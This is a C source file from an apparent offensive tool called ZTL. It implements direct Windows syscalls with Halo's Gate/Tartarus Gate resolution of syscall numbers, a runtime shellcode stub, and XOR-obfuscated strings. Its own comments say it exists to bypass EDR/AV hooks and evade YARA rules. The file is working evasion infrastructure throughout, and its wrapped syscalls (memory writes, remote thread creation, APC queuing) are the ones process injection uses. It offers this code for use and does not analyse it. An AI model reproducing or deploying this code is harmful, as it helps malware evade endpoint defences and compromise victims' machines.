/**
 * Direct Syscalls Module for ZTL (Pure C Rewrite)
 *
 * Provides direct syscall execution by:
 * 1. Resolving syscall numbers (SSN) at runtime from ntdll.dll
 * 2. Calling ASM stubs that execute the syscall instruction directly
 *
 * This completely bypasses userland API hooks installed by EDR/AV.
 *
 * SSN Resolution Strategy (Halo's Gate / Tartarus Gate):
 * - Primary: read SSN from unhooked Nt* stub (mov r10,rcx; mov eax,SSN)
 * - Fallback: search neighboring stubs (+/- 10) for unhooked neighbor,
 *   then compute target SSN (they are sequential in ntdll)
 *
 * R&D v2 improvements:
 * - Pure C (eliminates g++ cross-compilation dependency)
 * - PAGE_READWRITE for stub allocation, then PAGE_EXECUTE_READ (never RWX)
 * - XOR-obfuscated function name strings (anti-YARA)
 */

#ifdef _WIN32

#include <windows.h>
#include <winternl.h>
#include <string.h>
#include <stdarg.h>

/* ---- String obfuscation ---- */
#define SXOR 0x5A

static char* ds_decrypt_str(const BYTE* enc, int len, char* buf) {
    for (int i = 0; i < len; i++)
        buf[i] = (char)(enc[i] ^ SXOR);
    buf[len] = '\0';
    return buf;
}

/* "ntdll.dll" */
static const BYTE ENC_DS_NTDLL[] = {0x34,0x2E,0x3E,0x36,0x36,0x76,0x3E,0x36,0x36};

/* =========================================================================
 * Syscall Stub (shellcode approach for MSVC + fallback)
 * =========================================================================
 * MSVC doesn't support inline asm on x64, so we use a shellcode stub
 * that is patched with the SSN at runtime.
 *
 * Stub: mov r10, rcx; mov eax, SSN; syscall; ret
 */

/* Syscall shellcode template */
static unsigned char g_syscall_stub[] = {
    0x4C, 0x8B, 0xD1,                  /* mov r10, rcx          */
    0xB8, 0x00, 0x00, 0x00, 0x00,      /* mov eax, SSN (offset 4) */
    0x0F, 0x05,                         /* syscall               */
    0xC3                                /* ret                   */
};

static void* g_executable_stub = NULL;

/**
 * Initialize executable memory for the syscall stub.
 * Allocates RW → copies shellcode → marks RX (never RWX).
 */
static int init_syscall_stub(void) {
    if (g_executable_stub) return 1;

    /* Allocate as RW first (writing shellcode) */
    g_executable_stub = VirtualAlloc(NULL, sizeof(g_syscall_stub),
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!g_executable_stub) return 0;

    memcpy(g_executable_stub, g_syscall_stub, sizeof(g_syscall_stub));

    /* Transition to RX — never leave as RWX */
    DWORD old_protect;
    VirtualProtect(g_executable_stub, sizeof(g_syscall_stub),
        PAGE_EXECUTE_READ, &old_protect);

    return 1;
}

/**
 * Execute a direct syscall with the given SSN and up to 6 arguments.
 * Patches the SSN into the stub (RW transition), then calls it.
 */
static NTSTATUS execute_syscall_6(DWORD ssn,
    void* a1, void* a2, void* a3, void* a4, void* a5, void* a6)
{
    if (!g_executable_stub && !init_syscall_stub())
        return (NTSTATUS)0xC0000001L;  /* STATUS_UNSUCCESSFUL */

    /* Patch SSN: RX → RW → patch → RX */
    unsigned char* stub = (unsigned char*)g_executable_stub;
    DWORD old_protect;
    VirtualProtect(g_executable_stub, sizeof(g_syscall_stub),
        PAGE_READWRITE, &old_protect);
    *(DWORD*)(stub + 4) = ssn;
    VirtualProtect(g_executable_stub, sizeof(g_syscall_stub),
        PAGE_EXECUTE_READ, &old_protect);

    typedef NTSTATUS (*SyscallFunc)(void*, void*, void*, void*, void*, void*);
    SyscallFunc func = (SyscallFunc)g_executable_stub;
    return func(a1, a2, a3, a4, a5, a6);
}

/* ---- External ASM stubs (MinGW/GAS) ---- */
#ifndef _MSC_VER
extern NTSTATUS do_syscall(DWORD ssn, ...);
extern NTSTATUS do_syscall_4args(DWORD ssn, void* a1, void* a2, void* a3, void* a4);
extern NTSTATUS do_syscall_8args(DWORD ssn, void* a1, void* a2, void* a3, void* a4,
                                  void* a5, void* a6, void* a7, void* a8);
#endif

/* For MSVC: variadic wrapper that forwards to the shellcode stub */
#ifdef _MSC_VER
NTSTATUS do_syscall(DWORD ssn, ...) {
    va_list args;
    va_start(args, ssn);
    void* a1 = va_arg(args, void*);
    void* a2 = va_arg(args, void*);
    void* a3 = va_arg(args, void*);
    void* a4 = va_arg(args, void*);
    void* a5 = va_arg(args, void*);
    void* a6 = va_arg(args, void*);
    va_end(args);
    return execute_syscall_6(ssn, a1, a2, a3, a4, a5, a6);
}

NTSTATUS do_syscall_4args(DWORD ssn, void* a1, void* a2, void* a3, void* a4) {
    return execute_syscall_6(ssn, a1, a2, a3, a4, NULL, NULL);
}

NTSTATUS do_syscall_8args(DWORD ssn, void* a1, void* a2, void* a3, void* a4,
                           void* a5, void* a6, void* a7, void* a8) {
    /* 8-arg syscalls not fully supported via shellcode; forward first 6 */
    (void)a7; (void)a8;
    return execute_syscall_6(ssn, a1, a2, a3, a4, a5, a6);
}
#endif

/* =========================================================================
 * SSN Resolution
 * ========================================================================= */

typedef struct {
    const char* name;
    DWORD       ssn;
    int         resolved;   /* 0=no, 1=yes */
} SyscallEntry;

/* Common syscalls we need */
static SyscallEntry g_syscalls[] = {
    {"NtAllocateVirtualMemory",   0, 0},
    {"NtProtectVirtualMemory",    0, 0},
    {"NtWriteVirtualMemory",      0, 0},
    {"NtCreateThreadEx",          0, 0},
    {"NtFreeVirtualMemory",       0, 0},
    {"NtClose",                   0, 0},
    {"NtQueryInformationProcess", 0, 0},
    {"NtOpenProcess",             0, 0},
    {"NtReadVirtualMemory",       0, 0},
    {"NtResumeThread",            0, 0},
    {"NtSuspendThread",           0, 0},
    {"NtQueueApcThread",          0, 0},
    {"NtWaitForSingleObject",     0, 0},
    {"NtDelayExecution",          0, 0},
    {"NtQuerySystemInformation",  0, 0},
    {NULL, 0, 0}  /* Terminator */
};

static int g_ds_initialized = 0;
static int g_resolved_count = 0;

/**
 * Resolve SSN from ntdll function bytes.
 *
 * Standard Nt* syscall stub:
 *   4C 8B D1          mov r10, rcx
 *   B8 XX XX 00 00    mov eax, SSN
 *   0F 05             syscall
 *   C3                ret
 */
static DWORD resolve_ssn_from_bytes(BYTE* funcAddr) {
    if (!funcAddr) return 0xFFFFFFFF;

    /* Check for normal unhooked stub */
    if (funcAddr[0] == 0x4C && funcAddr[1] == 0x8B && funcAddr[2] == 0xD1 &&
        funcAddr[3] == 0xB8) {
        return *(DWORD*)(funcAddr + 4);
    }

    /* EDR may patch first bytes but leave SSN; search for B8 within 20 bytes */
    for (int i = 0; i < 20; i++) {
        if (funcAddr[i] == 0xB8 && funcAddr[i+2] == 0x00 && funcAddr[i+3] == 0x00) {
            return *(DWORD*)(funcAddr + i + 1);
        }
    }

    return 0xFFFFFFFF;
}

/**
 * Halo's Gate / Tartarus Gate: resolve SSN from neighboring stubs.
 *
 * If the target function is hooked, look at neighboring Nt* stubs
 * (±10 × 32 bytes apart) for an unhooked one, then compute our SSN
 * because SSNs are sequential in ntdll.
 */
static DWORD resolve_ssn_halos_gate(HMODULE hNtdll, BYTE* funcAddr) {
    if (!funcAddr) return 0xFFFFFFFF;

    DWORD ssn = resolve_ssn_from_bytes(funcAddr);
    if (ssn != 0xFFFFFFFF) return ssn;

    const int STUB_SIZE = 32;

    /* Search up to 10 stubs above */
    for (int i = 1; i <= 10; i++) {
        BYTE* neighbor = funcAddr - (i * STUB_SIZE);
        if (neighbor < (BYTE*)hNtdll) break;
        DWORD neighborSsn = resolve_ssn_from_bytes(neighbor);
        if (neighborSsn != 0xFFFFFFFF)
            return neighborSsn + (DWORD)i;
    }

    /* Search up to 10 stubs below */
    for (int i = 1; i <= 10; i++) {
        BYTE* neighbor = funcAddr + (i * STUB_SIZE);
        DWORD neighborSsn = resolve_ssn_from_bytes(neighbor);
        if (neighborSsn != 0xFFFFFFFF && neighborSsn >= (DWORD)i)
            return neighborSsn - (DWORD)i;
    }

    return 0xFFFFFFFF;
}

/* =========================================================================
 * Public API
 * ========================================================================= */

/**
 * Initialize direct syscalls by resolving all SSNs from ntdll.
 * Returns the number of resolved syscalls, or -1 on error.
 */
int init_direct_syscalls(void) {
    if (g_ds_initialized) return g_resolved_count;

    char ntdll_name[16];
    ds_decrypt_str(ENC_DS_NTDLL, sizeof(ENC_DS_NTDLL), ntdll_name);
    HMODULE hNtdll = GetModuleHandleA(ntdll_name);
    memset(ntdll_name, 0, sizeof(ntdll_name));
    if (!hNtdll) return -1;

    g_resolved_count = 0;

    for (int i = 0; g_syscalls[i].name != NULL; i++) {
        BYTE* funcAddr = (BYTE*)GetProcAddress(hNtdll, g_syscalls[i].name);
        if (!funcAddr) continue;

        DWORD ssn = resolve_ssn_halos_gate(hNtdll, funcAddr);
        if (ssn != 0xFFFFFFFF && ssn < 0x1000) {
            g_syscalls[i].ssn = ssn;
            g_syscalls[i].resolved = 1;
            g_resolved_count++;
        }
    }

    g_ds_initialized = 1;
    return g_resolved_count;
}

DWORD get_ssn(const char* function_name) {
    if (!function_name) return 0xFFFFFFFF;

    for (int i = 0; g_syscalls[i].name != NULL; i++) {
        if (strcmp(g_syscalls[i].name, function_name) == 0) {
            if (g_syscalls[i].resolved) return g_syscalls[i].ssn;
            break;
        }
    }

    /* Not cached — try dynamic resolution */
    char ntdll_name[16];
    ds_decrypt_str(ENC_DS_NTDLL, sizeof(ENC_DS_NTDLL), ntdll_name);
    HMODULE hNtdll = GetModuleHandleA(ntdll_name);
    memset(ntdll_name, 0, sizeof(ntdll_name));
    if (!hNtdll) return 0xFFFFFFFF;

    BYTE* funcAddr = (BYTE*)GetProcAddress(hNtdll, function_name);
    return funcAddr ? resolve_ssn_from_bytes(funcAddr) : 0xFFFFFFFF;
}

int get_syscall_count(void) { return g_resolved_count; }

int is_direct_syscalls_ready(void) {
    return (g_ds_initialized && g_resolved_count > 0) ? 1 : 0;
}

/* =========================================================================
 * Direct Syscall Wrappers
 * ========================================================================= */

NTSTATUS direct_NtAllocateVirtualMemory(
    HANDLE ProcessHandle, PVOID* BaseAddress, ULONG_PTR ZeroBits,
    PSIZE_T RegionSize, ULONG AllocationType, ULONG Protect)
{
    DWORD ssn = get_ssn("NtAllocateVirtualMemory");
    if (ssn == 0xFFFFFFFF) return (NTSTATUS)0xC0000001L;
    return do_syscall(ssn, ProcessHandle, BaseAddress,
        (void*)(ULONG_PTR)ZeroBits, RegionSize,
        (void*)(ULONG_PTR)AllocationType, (void*)(ULONG_PTR)Protect);
}

NTSTATUS direct_NtProtectVirtualMemory(
    HANDLE ProcessHandle, PVOID* BaseAddress, PSIZE_T RegionSize,
    ULONG NewProtect, PULONG OldProtect)
{
    DWORD ssn = get_ssn("NtProtectVirtualMemory");
    if (ssn == 0xFFFFFFFF) return (NTSTATUS)0xC0000001L;
    return do_syscall(ssn, ProcessHandle, BaseAddress, RegionSize,
        (void*)(ULONG_PTR)NewProtect, OldProtect);
}

NTSTATUS direct_NtWriteVirtualMemory(
    HANDLE ProcessHandle, PVOID BaseAddress, PVOID Buffer,
    SIZE_T NumberOfBytesToWrite, PSIZE_T NumberOfBytesWritten)
{
    DWORD ssn = get_ssn("NtWriteVirtualMemory");
    if (ssn == 0xFFFFFFFF) return (NTSTATUS)0xC0000001L;
    return do_syscall(ssn, ProcessHandle, BaseAddress, Buffer,
        (void*)NumberOfBytesToWrite, NumberOfBytesWritten);
}

NTSTATUS direct_NtFreeVirtualMemory(
    HANDLE ProcessHandle, PVOID* BaseAddress,
    PSIZE_T RegionSize, ULONG FreeType)
{
    DWORD ssn = get_ssn("NtFreeVirtualMemory");
    if (ssn == 0xFFFFFFFF) return (NTSTATUS)0xC0000001L;
    return do_syscall_4args(ssn, ProcessHandle, BaseAddress,
        RegionSize, (void*)(ULONG_PTR)FreeType);
}

NTSTATUS direct_NtClose(HANDLE Handle) {
    DWORD ssn = get_ssn("NtClose");
    if (ssn == 0xFFFFFFFF) return (NTSTATUS)0xC0000001L;
    return do_syscall(ssn, Handle);
}

NTSTATUS direct_NtQueryInformationProcess(
    HANDLE ProcessHandle, DWORD ProcessInformationClass,
    PVOID ProcessInformation, ULONG ProcessInformationLength,
    PULONG ReturnLength)
{
    DWORD ssn = get_ssn("NtQueryInformationProcess");
    if (ssn == 0xFFFFFFFF) return (NTSTATUS)0xC0000001L;
    return do_syscall(ssn, ProcessHandle,
        (void*)(ULONG_PTR)ProcessInformationClass,
        ProcessInformation, (void*)(ULONG_PTR)ProcessInformationLength,
        ReturnLength);
}

NTSTATUS direct_NtCreateThreadEx(
    PHANDLE ThreadHandle, ACCESS_MASK DesiredAccess,
    PVOID ObjectAttributes, HANDLE ProcessHandle,
    PVOID StartRoutine, PVOID Argument,
    ULONG CreateFlags, SIZE_T ZeroBits,
    SIZE_T StackSize, SIZE_T MaximumStackSize,
    PVOID AttributeList)
{
    DWORD ssn = get_ssn("NtCreateThreadEx");
    if (ssn == 0xFFFFFFFF) return (NTSTATUS)0xC0000001L;
    return do_syscall_8args(ssn, ThreadHandle,
        (void*)(ULONG_PTR)DesiredAccess, ObjectAttributes,
        ProcessHandle, StartRoutine, Argument,
        (void*)(ULONG_PTR)CreateFlags, (void*)ZeroBits);
}

#else
/* Non-Windows stubs */
int init_direct_syscalls(void)       { return 0; }
int get_syscall_count(void)          { return 0; }
unsigned int get_ssn(const char* n)  { (void)n; return 0xFFFFFFFF; }
int is_direct_syscalls_ready(void)   { return 0; }
#endif
